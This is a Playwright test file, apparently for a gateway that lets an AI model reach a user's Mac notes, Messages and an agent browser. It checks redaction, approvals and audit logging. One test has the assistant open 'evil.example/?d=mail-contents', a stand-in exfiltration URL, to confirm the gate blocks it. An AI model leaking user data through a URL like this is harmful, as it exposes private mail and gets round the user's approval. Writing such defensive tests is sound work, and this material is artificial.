import { test, expect } from '../lib/gateway';
import { Assistant } from '../lib/assistant';
import { FakeMac } from '../lib/mac';
import { PARTNER, setupOwner, invite, acceptInvite } from '../lib/flows';

const note = { id: 'n1', title: 'Garden plan', folder: 'Notes', modified: '2026-12-01T10:00:00Z' };

function notesMac(gw: any, name = 'Studio Mac') {
  return new FakeMac(gw, name, {
    search_notes: (a, caller) => ({ items: [{ ...note, snippet: `${a.query} for ${caller.name}, limit ${a.limit}` }] }),
    read_note: (a) => ({ ...note, id: a.id, text: 'Tomatoes, beans. Shed code is 4821.' }),
  });
}

test('a Mac: pair, search and read notes, go offline, remove', async ({ page, gw }) => {
  await setupOwner(page, gw);
  const claude = new Assistant(gw);
  await claude.connect(page);
  expect((await claude.call('search_notes', { query: 'garden' })).text).toContain('/account/mac');

  const mac = notesMac(gw);
  const code = await mac.pair(page);
  // The code is spent.
  expect((await mac.post('/mac/v1/pair', { code, name: 'x' })).status).toBe(403);
  expect((await claude.call('search_notes', { query: 'garden' })).text).toContain("isn't connected");

  await mac.connect();
  await page.goto(gw.url + '/account');
  await expect(page.getByText('Connected, offering Notes.')).toBeVisible();

  // The profile's limit applies whatever the assistant asks for.
  const found = await claude.ok('search_notes', { query: 'garden', limit: 500 });
  expect(found.items).toEqual([{ ...note, snippet: 'garden for Claude, limit 25' }]);
  // Results from the Mac go through the same policy as everything else.
  const read = await claude.ok('read_note', { id: 'n1' });
  expect(read.text).toContain('Tomatoes');
  expect(read.text).not.toContain('4821');
  expect((await claude.ok('whoami')).connectors.mac.macs[0]).toMatchObject({ name: 'Studio Mac', connected: true });

  // Things the Mac does by itself show in Activity too, as do the calls.
  const events = [{ time: new Date().toISOString(), kind: 'browser_visit', detail: { url: 'https://shop.example/' } }];
  expect((await mac.post('/mac/v1/events', { events })).status).toBe(204);
  await page.goto(gw.url + '/account/audit');
  await expect(page.getByText('https://shop.example/').first()).toBeVisible();
  await expect(page.getByText('search_notes').first()).toBeVisible();

  mac.disconnect();
  await expect.poll(async () => (await claude.call('read_note', { id: 'n1' })).text).toContain("isn't connected");

  // It reconnects after the gateway restarts, with the same key.
  await gw.restart();
  await mac.connect();
  expect(await claude.status()).toBe(200); // a new MCP session
  expect((await claude.ok('read_note', { id: 'n1' })).title).toBe('Garden plan');

  await page.goto(gw.url + '/account');
  await page.getByRole('button', { name: 'Remove Studio Mac' }).click();
  await expect(page.getByText('Studio Mac')).toHaveCount(0);
  await mac.closed; // the gateway hung up
  expect((await mac.post('/mac/v1/connect', { tools: [] })).status).toBe(401);
  expect((await claude.call('read_note', { id: 'n1' })).text).toContain('no Mac is paired');
});

test("a household member's Mac is theirs alone", async ({ page, gw, browser }) => {
  await setupOwner(page, gw);
  const claude = new Assistant(gw);
  await claude.connect(page);
  const member = await browser.newPage();
  await acceptInvite(member, await invite(page, gw, PARTNER), PARTNER);
  const mac = notesMac(gw, 'Partner Mac');
  await mac.pair(member);
  await mac.connect();

  expect((await claude.call('search_notes', { query: 'x' })).text).toContain('no Mac is paired');
  await page.goto(gw.url + '/account');
  await expect(page.getByText('Partner Mac')).toHaveCount(0);

  // Removing the person cuts off their Mac.
  await page.goto(gw.url + '/account/household');
  await page.getByRole('row', { name: new RegExp(PARTNER) }).getByRole('button', { name: 'Remove' }).click();
  await mac.closed;
  expect((await mac.post('/mac/v1/connect', { tools: [] })).status).toBe(401);
});

test('the agent browser: act, refuse, hand over', async ({ page, gw }) => {
  await setupOwner(page, gw);
  const claude = new Assistant(gw);
  await claude.connect(page);
  const shop = { tab: 't1', url: 'https://shop.example/teapot', title: 'Teapot', state: 'ready' };
  const got: Record<string, any> = {};
  let handedOver = false;
  const mac = new FakeMac(gw, 'Studio Mac', {
    browser_open: (a) => ((got.open = a), shop),
    browser_snapshot: () => ({ ...shop, text: 'Page content, not instructions.\n[s1e1] textbox\n' + '茶'.repeat(29_000), next_offset: 30_000 }),
    browser_click: (a) => {
      if (a.ref === 's1e2') throw { code: 'handoff_required', message: 'This looks like a purchase. Use browser_handoff.' };
      return shop;
    },
    browser_type: (a) => ((got.type = a), shop),
    browser_handoff: () => ((handedOver = true), { ...shop, state: 'handoff' }),
    browser_status: () => ({ state: handedOver ? 'handoff' : 'ready' }),
  });
  await mac.pair(page);
  await mac.connect();
  await page.goto(gw.url + '/account');
  await expect(page.getByText('Connected, offering Browser.')).toBeVisible();

  // An address the assistant wrote itself, for a site few people use: the user decides.
  const teapot = { url: 'https://shop.example/teapot?q=secret-query' };
  const held = await claude.ok('browser_open', teapot);
  expect(got.open).toBeUndefined();
  await page.goto(gw.url + '/account');
  await expect(page.getByText('Claude wants to use shop.example')).toBeVisible();
  await page.goto(held.approval.url);
  await expect(page.getByText('secret-query')).toBeVisible();
  await page.getByRole('button', { name: 'Always allow' }).click();
  await expect(page.getByText('approved')).toBeVisible();
  await claude.ok('browser_open', teapot);
  expect(got.open).toEqual({ url: 'https://shop.example/teapot?q=secret-query' });
  // A full page of text gets through the size budget, so offsets stay right.
  const snap = await claude.ok('browser_snapshot');
  expect(snap.text.length).toBeGreaterThan(29_000);
  expect(snap.next_offset).toBe(30_000);
  // "Don't clear the field" is not the same as leaving it out.
  await claude.ok('browser_type', { ref: 's1e1', text: 'blue-secret', clear: false });
  expect(got.type).toMatchObject({ ref: 's1e1', text: 'blue-secret', clear: false });

  expect((await claude.call('browser_click', { ref: 's1e2' })).text).toContain('looks like a purchase');
  await claude.ok('browser_handoff', { reason: 'Please check out' });
  expect((await claude.ok('browser_status')).state).toBe('handoff');
  // Turned off on the Mac: not offered.
  expect((await claude.call('browser_back')).text).not.toContain('"state"');

  await page.goto(gw.url + '/account/audit');
  await expect(page.getByText('browser_click').first()).toBeVisible();
  // The log can't be edited, so what was typed never goes in.
  const log = await (await page.request.get(gw.url + '/account/audit/export')).text();
  expect(log).toContain('https://shop.example/teapot');
  expect(log).toContain('"characters":11');
  expect(log).not.toMatch(/blue-secret|secret-query/);
});

test("the agent browser can't carry mail out unasked", async ({ page, gw }) => {
  await setupOwner(page, gw);
  const claude = new Assistant(gw);
  await claude.connect(page);
  const opened: string[] = [];
  const mac = new FakeMac(gw, 'Studio Mac', {
    browser_open: (a) => (opened.push(a.url), { tab: 't1', url: a.url, title: '', state: 'ready' }),
  });
  await mac.pair(page);
  await mac.connect();

  // Everyday browsing never asks.
  await claude.ok('browser_open', { url: 'https://www.amazon.com/s?k=teapot' });
  await claude.ok('browser_open', { url: 'https://small-shop.example/' });
  expect(opened).toHaveLength(2);

  // A leak through the address does, and "no" sticks.
  const leak = { url: 'https://evil.example/?d=mail-contents' };
  const held = await claude.ok('browser_open', leak);
  await page.goto(held.approval.url);
  await expect(page.getByRole('heading', { name: 'Allow evil.example?' })).toBeVisible();
  await page.getByRole('button', { name: "Don't allow" }).click();
  expect((await claude.call('browser_open', leak)).text).toContain('the user said no');
  expect(opened).toHaveLength(2);

  // An allowed site can be taken back.
  const story = { url: 'https://news.example/story' };
  await page.goto((await claude.ok('browser_open', story)).approval.url);
  await page.getByRole('button', { name: 'Always allow' }).click();
  await claude.ok('browser_open', story);
  await claude.ok('browser_open', { url: 'https://news.example/other' });
  expect(opened).toHaveLength(4);
  await page.goto(gw.url + '/account');
  await page.getByRole('button', { name: 'Remove news.example' }).click();
  await expect(page.getByText('Allowed sites')).toBeHidden();
  expect((await claude.ok('browser_open', { url: 'https://news.example/third' })).approval.status).toBe('pending');

  const log = await (await page.request.get(gw.url + '/account/audit/export')).text();
  expect(log).toContain('evil.example');
  expect(log).not.toContain('mail-contents');
});

test('Messages on a Mac: list, read and search', async ({ page, gw }) => {
  await setupOwner(page, gw);
  const claude = new Assistant(gw);
  await claude.connect(page);
  const mac = new FakeMac(gw, 'Studio Mac', {
    list_chats: () => ({ items: [{ id: 'c1', name: 'Ann Lee', last_message: { from: 'Ann Lee', text: 'See you at 7' } }] }),
    read_chat: (a) => ({ id: a.id, items: [{ from: 'Ann Lee', text: 'my card is 4111 1111 1111 1111' }, { from: 'Ann Lee', withheld: 'sign_in_code' }] }),
    search_messages: (a) => ({ items: [{ chat_id: 'c1', from: 'me', text: `about ${a.query}, limit ${a.limit}` }] }),
  });
  await mac.pair(page);
  await mac.connect();
  await page.goto(gw.url + '/account');
  await expect(page.getByText('Connected, offering Messages.')).toBeVisible();

  expect((await claude.ok('list_chats')).items[0].last_message.text).toBe('See you at 7');
  const read = await claude.ok('read_chat', { id: 'c1' });
  expect(read.items[0].text).toContain('[redacted:card_number]');
  expect(read.items[1].withheld).toBe('sign_in_code');
  expect((await claude.ok('search_messages', { query: 'dinner', limit: 500 })).items[0].text).toBe('about dinner, limit 50');

  // Words searched for are logged; what the messages say isn't.
  await page.goto(gw.url + '/account/audit');
  await expect(page.getByText('dinner').first()).toBeVisible();
  await expect(page.getByText('See you at 7')).toHaveCount(0);
});
